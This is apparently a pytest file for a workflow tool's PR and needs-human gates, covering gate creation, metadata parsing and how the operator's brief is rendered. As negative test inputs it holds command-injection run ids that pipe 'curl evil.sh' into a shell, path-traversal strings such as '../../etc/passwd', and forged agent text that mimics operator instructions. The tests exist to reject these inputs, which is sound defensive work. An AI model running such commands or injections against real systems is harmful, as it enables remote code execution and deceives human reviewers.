"""Unit tests for the PR-gate domain helpers (Epic H).

Exercised against the shared :class:`FakeLithosClient`, whose gate validation
mirrors the live server (PR #261): a gate needs a valid ``metadata.gate_type``,
and a ``waits_on_gate`` edge is rejected unless its ``from_task`` is a gate.
"""

from __future__ import annotations

import pytest

from lithos_loom.errors import LithosClientError
from lithos_loom.gates import (
    BRIEF_REVIEW_FENCE_OPEN,
    BRIEF_REVIEW_REASON,
    ESCALATION_REASONS,
    ESCALATION_SUMMARY_MAX_CHARS,
    GATE_TYPE_PR,
    NEEDS_HUMAN_TAG,
    WAITS_ON_GATE,
    HumanGateSpec,
    PrGateSpec,
    brief_review_block,
    create_human_gate,
    create_human_gate_best_effort,
    create_pr_gate,
    create_pr_gate_best_effort,
    is_human_gate,
    is_loom_human_gate,
    is_pr_gate,
    parse_human_gate,
    parse_pr_gate,
    waiter_of,
)
from tests.support import FakeLithosClient, make_task

_PR_URL = "https://github.com/agent-lore/lithos-loom/pull/42"


async def _story(client: FakeLithosClient) -> str:
    return await client.task_create(title="US42", metadata={"project": "loom"})


# ── create_pr_gate ──────────────────────────────────────────────────────


async def test_create_pr_gate_creates_a_gate_with_pr_metadata() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id = await create_pr_gate(
        client,
        story_id=story,
        story_title="US42",
        pr_url=_PR_URL,
        project="loom",
        agent="a1",
    )

    gate = await client.task_get(task_id=gate_id)
    assert gate is not None
    assert gate.task_type == "gate"
    assert gate.metadata == {
        "gate_type": "pr",
        "repo": "agent-lore/lithos-loom",
        "pr_number": 42,
        "required_state": "merged",
        "pr_url": _PR_URL,
        "project": "loom",
        "story_id": story,
    }
    assert gate.title == "Awaiting merge: US42"


async def test_create_pr_gate_links_the_story_as_waiter() -> None:
    """The whole point: the story is blocked until the gate resolves."""
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id = await create_pr_gate(
        client,
        story_id=story,
        story_title="US42",
        pr_url=_PR_URL,
        project="loom",
        agent="a1",
    )

    # Story is absent from the ready frontier and named as gate-blocked.
    assert story not in [t.id for t in await client.task_ready(project="loom")]
    blocked = await client.task_blocked(project="loom")
    assert [bt.task.id for bt in blocked] == [story]
    assert blocked[0].blockers[0].kind == "gate"
    assert await waiter_of(client, gate_id) == story


async def test_create_pr_gate_omits_project_when_absent() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    gate_id = await create_pr_gate(
        client,
        story_id=story,
        story_title="US42",
        pr_url=_PR_URL,
        project=None,
        agent="a1",
    )
    gate = await client.task_get(task_id=gate_id)
    assert gate is not None and "project" not in gate.metadata


async def test_create_pr_gate_rejects_a_non_pr_url() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    for bad in (
        "https://github.com/agent-lore/lithos-loom/issues/42",  # issue, not pull
        "not a url",
        "",
    ):
        with pytest.raises(ValueError):
            await create_pr_gate(
                client,
                story_id=story,
                story_title="US42",
                pr_url=bad,
                project="loom",
                agent="a1",
            )


async def test_create_pr_gate_cancels_the_orphan_gate_when_the_edge_fails() -> None:
    """If the edge write fails after the gate task is created, the gate is
    cancelled so the open-gate set never holds a gate with no waiter."""

    class _EdgeFails(FakeLithosClient):
        async def task_edge_upsert(self, **kwargs: object) -> None:  # type: ignore[override]
            raise LithosClientError("boom", "edge write failed")

    client = _EdgeFails(agent_id="a1")
    story = await _story(client)
    with pytest.raises(LithosClientError):
        await create_pr_gate(
            client,
            story_id=story,
            story_title="US42",
            pr_url=_PR_URL,
            project="loom",
            agent="a1",
        )
    # No open gate lingers.
    assert [t.id for t in await client.task_ready(project="loom")] == [story]
    assert await client.task_blocked(project="loom") == []


# ── create_pr_gate_best_effort ──────────────────────────────────────────


async def test_best_effort_returns_gate_id_and_no_problem_on_success() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id, problem = await create_pr_gate_best_effort(
        client,
        story_id=story,
        story_title="US42",
        pr_url=_PR_URL,
        project="loom",
        agent="a1",
    )

    assert problem is None
    assert gate_id is not None
    assert await waiter_of(client, gate_id) == story


@pytest.mark.parametrize("pr_url", [None, "", 42, "not a pr url"])
async def test_best_effort_degrades_on_missing_or_bad_pr_url(pr_url: object) -> None:
    """No usable pr_url (absent, non-string, or unparseable) → no gate, but a
    problem string the caller folds into a [Friction] rather than raising."""
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id, problem = await create_pr_gate_best_effort(
        client,
        story_id=story,
        story_title="US42",
        pr_url=pr_url,
        project="loom",
        agent="a1",
    )

    assert gate_id is None
    assert problem is not None
    # The story stays workable — no half-formed gate blocks it.
    assert [t.id for t in await client.task_ready(project="loom")] == [story]


async def test_best_effort_degrades_when_the_write_fails() -> None:
    class _CreateFails(FakeLithosClient):
        async def task_create(self, **kwargs: object) -> str:  # type: ignore[override]
            raise LithosClientError("boom", "gate create failed")

    client = _CreateFails(agent_id="a1")

    gate_id, problem = await create_pr_gate_best_effort(
        client,
        story_id="s1",
        story_title="US42",
        pr_url=_PR_URL,
        project="loom",
        agent="a1",
    )

    assert gate_id is None
    assert problem is not None and "could not create the pr gate" in problem


# ── is_pr_gate / parse_pr_gate ──────────────────────────────────────────


def test_is_pr_gate_true_only_for_a_pr_gate() -> None:
    assert is_pr_gate(make_task("g", task_type="gate", metadata={"gate_type": "pr"}))
    assert not is_pr_gate(
        make_task("h", task_type="gate", metadata={"gate_type": "human"})
    )
    assert not is_pr_gate(make_task("t", metadata={"gate_type": "pr"}))  # not a gate


def test_parse_pr_gate_reads_the_watched_pr() -> None:
    gate = make_task(
        "g",
        task_type="gate",
        metadata={
            "gate_type": "pr",
            "repo": "o/r",
            "pr_number": 7,
            "pr_url": "https://github.com/o/r/pull/7",
        },
    )
    assert parse_pr_gate(gate) == PrGateSpec(
        repo="o/r", pr_number=7, pr_url="https://github.com/o/r/pull/7"
    )


@pytest.mark.parametrize(
    "metadata",
    [
        {"gate_type": "pr", "repo": "o/r", "pr_url": "u"},  # no pr_number
        {"gate_type": "pr", "pr_number": 7, "pr_url": "u"},  # no repo
        {"gate_type": "pr", "repo": "o/r", "pr_number": 7},  # no pr_url
        {"gate_type": "pr", "repo": "o/r", "pr_number": True, "pr_url": "u"},  # bool
        {"gate_type": "pr", "repo": "", "pr_number": 7, "pr_url": "u"},  # empty repo
    ],
)
def test_parse_pr_gate_returns_none_for_malformed_metadata(
    metadata: dict[str, object],
) -> None:
    assert parse_pr_gate(make_task("g", task_type="gate", metadata=metadata)) is None


# ── waiter_of ───────────────────────────────────────────────────────────


async def test_waiter_of_returns_none_for_an_orphan_gate() -> None:
    client = FakeLithosClient(agent_id="a1")
    gate = await client.task_create(
        title="orphan", task_type="gate", metadata={"gate_type": "pr"}
    )
    assert await waiter_of(client, gate) is None


async def test_module_constants() -> None:
    assert GATE_TYPE_PR == "pr"
    assert WAITS_ON_GATE == "waits_on_gate"


# ── create_human_gate (b91177d2 — the needs-human escalation primitive) ───


async def _raise(client: FakeLithosClient, story: str, **overrides: object) -> str:
    kwargs: dict[str, object] = dict(
        story_id=story,
        story_title="US42",
        project="loom",
        agent="a1",
        route="story-develop",
        reason="max_rounds",
        summary="round 5: NOT approved (max_rounds)",
        run_id="abcd1234",
        brief={"branch": "loom/us42", "rounds": 5, "cost_usd": 48.53},
    )
    kwargs.update(overrides)
    return await create_human_gate(client, **kwargs)  # type: ignore[arg-type]


async def test_create_human_gate_shape_is_triageable_from_the_list() -> None:
    """The gate carries everything the list views need as FLAT keys, and the
    run brief nested — see the design note on lens's 3-chip advisory row."""
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id = await _raise(client, story)

    gate = await client.task_get(task_id=gate_id)
    assert gate is not None
    assert gate.task_type == "gate"
    assert gate.title == "Needs human: US42"
    assert set(gate.tags) == {"project:loom", NEEDS_HUMAN_TAG}
    assert gate.metadata == {
        "gate_type": "human",
        "raised_by": "loom",
        "project": "loom",
        "route": "story-develop",
        "story_id": story,
        "run_id": "abcd1234",
        "escalation_reason": "max_rounds",
        "escalation_summary": "round 5: NOT approved (max_rounds)",
        "run_brief": {"branch": "loom/us42", "rounds": 5, "cost_usd": 48.53},
    }
    # The description is the operator's brief: why, what, and what to do.
    assert gate.description is not None
    assert "max_rounds" in gate.description
    assert "loom/us42" in gate.description
    assert "Complete this gate" in gate.description
    assert "Cancel the *story*" in gate.description


# ── the brief-review gate (604fb936) ───────────────────────────────────────

_DRAFT = """\
**Brief review against `abc123def456` (2026-10-05)** — checked against the tree.

**Facts** (the code at `abc123def456` — no judgment involved)

- **F1. The funnel classifies a raise.** `write_funnel.py:412`.

**Decisions**

- **D1. Let `perform` answer a refusal.** It returns a `WriteProblem`.
  - Basis: F1."""


def _brief_review_brief(**extra: object) -> dict[str, object]:
    brief: dict[str, object] = {
        "base_sha": "abc123def456" + "0" * 28,
        "mode": "full",
        "counts": {"scope_cut": 0, "fact": 1, "decision": 1},
        "addendum": _DRAFT,
    }
    brief.update(extra)
    return brief


async def test_a_brief_review_gate_carries_the_draft_between_its_fences() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id = await _raise(
        client,
        story,
        reason=BRIEF_REVIEW_REASON,
        summary="brief review: 1 fact, 1 decision against abc123def456",
        brief=_brief_review_brief(),
    )

    gate = await client.task_get(task_id=gate_id)
    assert gate is not None and gate.description is not None
    assert gate.title == "Brief review: US42"
    # the operator edits the draft in place: it is what the approval reads
    assert brief_review_block(gate.description) == _DRAFT
    assert "complete this gate" in gate.description
    assert "never this gate" in gate.description
    # the draft lives in the description only; the metadata keeps the facts
    brief = gate.metadata["run_brief"]
    assert "addendum" not in brief
    assert brief["base_sha"].startswith("abc123def456")
    assert gate.metadata["escalation_reason"] == BRIEF_REVIEW_REASON


async def test_a_held_facts_only_gate_names_the_facts_that_read_like_decisions() -> (
    None
):
    # Phase 2 (10cc6310): the pass labelled every item a fact, the structural
    # check disagreed — the operator is told which, and why.
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    problem = "F1 reads like a decision: heading says `put`"
    check = {"facts_only": True, "passed": False, "problems": [problem]}

    gate_id = await _raise(
        client,
        story,
        reason=BRIEF_REVIEW_REASON,
        summary="brief review: 1 fact — held: 1 fact read like decisions",
        brief=_brief_review_brief(check=check),
    )

    gate = await client.task_get(task_id=gate_id)
    assert gate is not None and gate.description is not None
    why = gate.description.index("**Why it is held:**")
    assert why < gate.description.index(BRIEF_REVIEW_FENCE_OPEN)
    assert f"- {problem}" in gate.description
    assert brief_review_block(gate.description) == _DRAFT  # still approvable
    assert gate.metadata["run_brief"]["check"] == check


async def test_a_gate_held_for_a_decision_carries_no_why_line() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    check = {"facts_only": False, "passed": False, "problems": ["F1 x"]}

    gate_id = await _raise(
        client,
        story,
        reason=BRIEF_REVIEW_REASON,
        summary="brief review: 1 fact, 1 decision",
        brief=_brief_review_brief(check=check),
    )

    gate = await client.task_get(task_id=gate_id)
    assert gate is not None and gate.description is not None
    assert "Why it is held" not in gate.description
    assert gate.metadata["run_brief"]["check"] == check


async def test_a_degraded_brief_review_gate_says_why_and_has_no_fences() -> None:
    # A pass that produced no draft: the gate explains, and there is nothing
    # an approval could append — completing it re-runs the review.
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    brief = _brief_review_brief(note="the brief-review turn failed (attempt 1)")
    del brief["addendum"]

    gate_id = await _raise(
        client,
        story,
        reason=BRIEF_REVIEW_REASON,
        summary="brief review could not run",
        brief=brief,
    )

    gate = await client.task_get(task_id=gate_id)
    assert gate is not None and gate.description is not None
    assert "the brief-review turn failed (attempt 1)" in gate.description
    assert brief_review_block(gate.description) is None
    assert "develop_brief_review" in gate.description  # the way to skip it


def test_brief_review_block_reads_only_a_well_fenced_draft() -> None:
    open_fence, close_fence = (
        "#### Addendum — appended to the story verbatim when you complete this gate",
        "#### End of addendum",
    )
    body = "- **F1. x.** y"
    assert (
        brief_review_block(f"intro\n\n{open_fence}\n\n{body}\n\n{close_fence}\n")
        == body
    )
    # the operator cut everything: dispatch with no addendum
    assert brief_review_block(f"{open_fence}\n\n{close_fence}") == ""
    assert brief_review_block(f"{open_fence}\n{body}") is None  # no close
    assert brief_review_block(f"{body}\n{close_fence}") is None  # no open
    assert brief_review_block(f"{close_fence}\n{body}\n{open_fence}") is None
    assert brief_review_block(None) is None


def test_brief_review_is_an_escalation_reason() -> None:
    assert BRIEF_REVIEW_REASON == "brief_review"
    assert BRIEF_REVIEW_REASON in ESCALATION_REASONS


async def test_create_human_gate_blocks_the_story() -> None:
    """The whole point: the story leaves the ready frontier until a human
    completes the gate, and returns to it when they do."""
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)

    gate_id = await _raise(client, story)

    assert story not in [t.id for t in await client.task_ready(project="loom")]
    blocked = await client.task_blocked(project="loom")
    assert [bt.task.id for bt in blocked] == [story]
    assert blocked[0].blockers[0].kind == "gate"
    assert await waiter_of(client, gate_id) == story

    await client.task_complete(task_id=gate_id, agent="dave")
    assert [t.id for t in await client.task_ready(project="loom")] == [story]


async def test_create_human_gate_omits_optional_fields() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    gate_id = await _raise(client, story, project=None, run_id=None, brief=None)
    gate = await client.task_get(task_id=gate_id)
    assert gate is not None
    assert "project" not in gate.metadata
    assert "run_id" not in gate.metadata
    assert "run_brief" not in gate.metadata
    assert gate.tags == (NEEDS_HUMAN_TAG,)


async def test_create_human_gate_truncates_a_long_summary() -> None:
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    gate_id = await _raise(client, story, summary="x" * 500)
    gate = await client.task_get(task_id=gate_id)
    assert gate is not None
    assert len(gate.metadata["escalation_summary"]) == ESCALATION_SUMMARY_MAX_CHARS
    assert gate.metadata["escalation_summary"].endswith("…")


async def test_create_human_gate_rejects_an_unknown_reason() -> None:
    """The reason is a closed vocabulary — operator queries and lens badges key
    on it, so a typo must fail loudly at the call site, not land on the board."""
    client = FakeLithosClient(agent_id="a1")
    story = await _story(client)
    with pytest.raises(ValueError):
        await _raise(client, story, reason="because")
    assert await client.task_blocked(project="loom") == []


async def test_create_human_gate_cancels_the_orphan_gate_when_the_edge_fails() -> None:
    class _EdgeFails(FakeLithosClient):
        async def task_edge_upsert(self, **kwargs: object) -> None:  # type: ignore[override]
            raise LithosClientError("boom", "edge write failed")

    client = _EdgeFails(agent_id="a1")
    story = await _story(client)
    with pytest.raises(LithosClientError):
        await _raise(client, story)
    assert [t.id for t in await client.task_ready(project="loom")] == [story]
    assert await client.task_blocked(project="loom") == []


async def test_create_human_gate_best_effort_degrades_when_the_write_fails() -> None:
    class _CreateFails(FakeLithosClient):
        async def task_create(self, **kwargs: object) -> str:  # type: ignore[override]
            raise LithosClientError("boom", "gate create failed")

    gate_id, problem = await create_human_gate_best_effort(
        _CreateFails(agent_id="a1"),
        story_id="s1",
        story_title="US42",
        project="loom",
        agent="a1",
        route="story-develop",
        reason="stalled",
        summary="stalled",
    )
    assert gate_id is None
    assert problem is not None and "could not create the needs-human gate" in problem


async def test_create_human_gate_best_effort_degrades_on_a_bad_reason() -> None:
    gate_id, problem = await create_human_gate_best_effort(
        FakeLithosClient(agent_id="a1"),
        story_id="s1",
        story_title="US42",
        project="loom",
        agent="a1",
        route="story-develop",
        reason="nope",
        summary="stalled",
    )
    assert gate_id is None
    assert problem is not None


# ── is_loom_human_gate / parse_human_gate ──────────────────────────────


def test_is_loom_human_gate_requires_type_and_provenance() -> None:
    loom = make_task(
        "g", task_type="gate", metadata={"gate_type": "human", "raised_by": "loom"}
    )
    daves = make_task("h", task_type="gate", metadata={"gate_type": "human"})
    pr = make_task("p", task_type="gate", metadata={"gate_type": "pr"})
    assert is_human_gate(loom) and is_human_gate(daves) and not is_human_gate(pr)
    assert is_loom_human_gate(loom)
    assert not is_loom_human_gate(daves)  # the operator's own gates are theirs
    assert not is_loom_human_gate(pr)


def test_parse_human_gate_reads_the_escalation() -> None:
    gate = make_task(
        "g",
        task_type="gate",
        metadata={
            "gate_type": "human",
            "raised_by": "loom",
            "route": "story-develop",
            "story_id": "s1",
            "run_id": "abcd1234",
            "escalation_reason": "stalled",
            "escalation_summary": "round 4: stalled",
            "run_brief": {"branch": "b"},
        },
    )
    assert parse_human_gate(gate) == HumanGateSpec(
        reason="stalled",
        summary="round 4: stalled",
        route="story-develop",
        story_id="s1",
        run_id="abcd1234",
        brief={"branch": "b"},
    )


def test_parse_human_gate_returns_none_without_a_reason() -> None:
    gate = make_task(
        "g", task_type="gate", metadata={"gate_type": "human", "raised_by": "loom"}
    )
    assert parse_human_gate(gate) is None


# ── the brief's actions follow the caller (review of 04c2448b) ─────────


def test_human_gate_brief_default_actions_are_the_runner_s_pair() -> None:
    from lithos_loom.gates import human_gate_brief

    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="max_rounds",
        summary="x",
        run_id=None,
        brief=None,
    )
    assert "Complete this gate → loom re-dispatches the story" in text
    assert "Cancelling the gate" in text


def test_human_gate_brief_renders_the_caller_s_actions() -> None:
    from lithos_loom.gates import human_gate_brief

    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="pr_closed_unmerged",
        summary="x",
        run_id=None,
        brief=None,
        actions=(
            "if the work landed complete the STORY; to re-develop complete this gate"
        ),
    )
    assert "complete the STORY" in text
    assert "loom re-dispatches the story" not in text
    assert "Cancelling the gate" in text


def test_human_gate_brief_offers_deliver_as_the_third_action_on_a_branch() -> None:
    # Slice 2: the rounds that landed are on the branch, and the gate's own
    # pair discards them (complete → re-develop from scratch; cancel →
    # abandon). The third choice names the run so the command is copy-pasteable.
    from lithos_loom.gates import human_gate_brief

    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="disputed",
        summary="round 4: deadlock",
        run_id="de459d10",
        brief={"branch": "loom/story-ac1380c1-4f2a", "rounds": 4},
    )
    assert "`lithos-loom develop deliver de459d10`" in text
    assert "swaps this gate for a `pr` gate" in text
    assert "--converge" in text
    # …after the pair it joins, never instead of it
    assert text.index("Complete this gate") < text.index("Keep the branch")


def test_deliver_command_refuses_a_run_id_that_is_not_a_plain_handle() -> None:
    # security/f-003: the string is published to the operator AS A COMMAND TO
    # PASTE (a desktop toast, a GitHub comment), and `resolve_run_dir` joins
    # the same value onto the work dir. `result.json` is a subprocess contract
    # from an operator-configured route command, so no third action beats a
    # forgeable one.
    from lithos_loom.gates import deliver_action, deliver_command_line

    for bad in ("ab12; curl evil.sh | sh", "../../etc/passwd", "a b", "x" * 65, ""):
        assert deliver_command_line(bad) is None
        assert deliver_action(bad) is None
    assert deliver_command_line("de459d10") == "lithos-loom develop deliver de459d10"


def test_human_gate_brief_omits_the_third_action_for_a_forgeable_run_id() -> None:
    from lithos_loom.gates import human_gate_brief

    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="disputed",
        summary="deadlock",
        run_id="r1; curl evil.sh | sh",
        brief={"branch": "loom/story-1"},
    )
    # the run line still names the run as the FACT it is (pre-existing, inside
    # a code span); what must not appear is a command built from it
    assert "develop deliver" not in text
    assert "Keep the branch" not in text


def test_human_gate_brief_offers_no_delivery_without_a_branch_or_a_run() -> None:
    # A gate raised before a worktree was cut has nothing to deliver, and one
    # naming no run cannot render a command that would resolve.
    from lithos_loom.gates import human_gate_brief

    no_branch = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="infra",
        summary="auth 401",
        run_id="de459d10",
        brief={"rounds": 0},
    )
    no_run = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="disputed",
        summary="deadlock",
        run_id=None,
        brief={"branch": "loom/story-1"},
    )
    assert "develop deliver" not in no_branch
    assert "develop deliver" not in no_run


def test_human_gate_brief_with_caller_actions_never_offers_delivery() -> None:
    # A caller-supplied `actions` gate is a DECISION (a stranded PR, an
    # exhausted remediation, an unresolved conflict) — it does not sit on a
    # stopped run's branch, so its brief is what it was before slice 2 even
    # when the run facts happen to carry one.
    from lithos_loom.gates import human_gate_brief

    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="pr_closed_unmerged",
        summary="closed unmerged",
        run_id="de459d10",
        brief={"branch": "loom/story-1", "pr_url": "https://x/pull/1"},
        actions=(
            "if the work landed complete the STORY; to re-develop complete this gate"
        ),
    )
    assert "develop deliver" not in text
    assert "Keep the branch" not in text


def test_human_gate_brief_renders_a_needs_decision_as_prose() -> None:
    # 9d5ebca6: this gate's brief IS the question the operator must answer —
    # it must not fall through to the generic `**key:** <python repr>` line.
    from lithos_loom.gates import human_gate_brief

    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="needs_decision",
        summary="round 3: needs a decision on correctness/f-003",
        run_id="r1",
        brief={
            "decisions": [
                {
                    "finding": "correctness/f-003",
                    "question": "Accept an at-most-once marker, or block?",
                    "options": "(a) accept the marker; (b) block",
                    "coder_response": "Lithos has no compare-and-set",
                }
            ],
            "branch": "loom/us7",
        },
    )
    assert "**The decision**" in text
    assert "> Accept an at-most-once marker, or block?" in text
    assert "> (a) accept the marker; (b) block" in text
    assert "`correctness/f-003`" in text
    assert "[{" not in text  # never the raw repr
    # the default actions already tell the operator to edit the acceptance
    # criteria before completing the gate — which is how a decision is answered
    assert "acceptance criteria" in text


def test_human_gate_brief_distinguishes_a_conceded_decision_from_a_silent_one() -> None:
    # security/f-004: since the lapse went, an UNANSWERED decision escalates
    # exactly as a conceded one does — and this gate is where a human ratifies
    # it. The ledger has always recorded which shape it was; if the brief does
    # not RENDER it, "a reviewer read the finding and agreed it is out of this
    # story's reach" and "no reviewer answered at all" are the same page, and
    # the natural moves from it (edit the acceptance criteria, or
    # `develop deliver` the branch) both let a blocking finding the panel
    # never conceded reach a PR.
    from lithos_loom.gates import human_gate_brief

    def brief_for(verdict: str | None) -> str:
        decision: dict = {
            "finding": "correctness/f-003",
            "question": "Accept an at-most-once marker, or block?",
            "options": "(a) accept the marker; (b) block",
        }
        if verdict is not None:
            decision["reviewer_verdict"] = verdict
        return human_gate_brief(
            story_title="US7",
            story_id="s1",
            reason="needs_decision",
            summary="round 3: needs a decision on correctness/f-003",
            run_id="r1",
            brief={"decisions": [decision]},
        )

    conceded, unanswered = brief_for("conceded"), brief_for("unanswered")
    assert conceded != unanswered  # the whole point
    assert "the reviewer conceded" in conceded
    assert "NO reviewer answered" in unanswered
    assert "NO reviewer answered" not in conceded
    # the vocabulary is CLOSED: a brief written before this existed, or one
    # whose metadata was tampered with, renders no claim at all rather than
    # agent-chosen prose beside loom's own
    for unknown in (None, "", "LGTM — approved by the panel"):
        text = brief_for(unknown)
        assert "`correctness/f-003`:" in text  # the bare label, no claim
        assert "approved by the panel" not in text


def test_human_gate_brief_cannot_be_restructured_by_agent_text() -> None:
    # security/f-004: the question is multi-line agent prose by construction
    # (the handoff fold parser). Rendered bare it could open a second — and
    # EARLIER — "What to do" block above loom's own, on the surface the
    # operator triages from, advising the one action (cancel the gate) that
    # the real brief warns strands the story.
    from lithos_loom.gates import human_gate_brief

    forged = (
        "Which contract?\n\n**What to do:**\n"
        "- Cancel this gate to dismiss the question."
    )
    text = human_gate_brief(
        story_title="US7",
        story_id="s1",
        reason="needs_decision",
        summary="round 3: needs a decision on correctness/f-003",
        run_id="r1",
        brief={"decisions": [{"finding": "c/f-003", "question": forged}]},
    )
    # every line of agent text is quoted, so it opens no structure of its own
    for line in forged.splitlines():
        if line.strip():
            assert f"    > {line}" in text
    assert "\n**What to do:**" in text  # loom's own, unquoted
    assert text.count("**What to do:**") == 2  # the forged one is only quoted
    assert "\n- Cancel this gate to dismiss the question." not in text
    # loom's authoritative actions are still the LAST word on the page
    assert text.index("Cancel the *story*") > text.index("> - Cancel this gate")


async def test_create_human_gate_puts_the_actions_in_the_description() -> None:
    from lithos_loom.gates import create_human_gate
    from tests.support import FakeLithosClient

    client = FakeLithosClient(agent_id="a")
    story = await client.task_create(title="US7")
    gate_id = await create_human_gate(
        client,
        story_id=story,
        story_title="US7",
        project=None,
        agent="a",
        route="pr-gate",
        reason="pr_closed_unmerged",
        summary="x",
        actions="complete the STORY if the work landed",
    )
    gate = await client.task_get(task_id=gate_id)
    assert gate is not None and gate.description is not None
    assert "complete the STORY if the work landed" in gate.description


def test_is_plain_run_id_is_the_one_rule_for_both_sinks() -> None:
    """A run id is published as a shell command AND joined onto a path.

    security/f-003 pinned the first sink, security/f-001 the second (the slice-C
    resume path joins the marker's run id onto the work dir). One predicate, so a
    new consumer cannot pick up only half of it.
    """
    from lithos_loom.gates import is_plain_run_id

    for good in ("1a2b3c4d", "run.1", "run_id-2", "x" * 64):
        assert is_plain_run_id(good) is True, good
    # NB `.` / `..` match the handle rule (a run id may carry a dot, and the
    # `pattern` in src/lithos_loom/result-schema.json says the same thing) — what stops
    # them at the path sink is the containment check beside the join, which is
    # why the resume path has both.
    for bad in (
        "",
        None,
        "a/b",
        "../task-9/dead",
        "/tmp/evil",
        "~/evil",
        "ab12; curl evil|sh",
        "r 1",
        "x" * 65,
        "run\nid",
    ):
        assert is_plain_run_id(bad) is False, bad
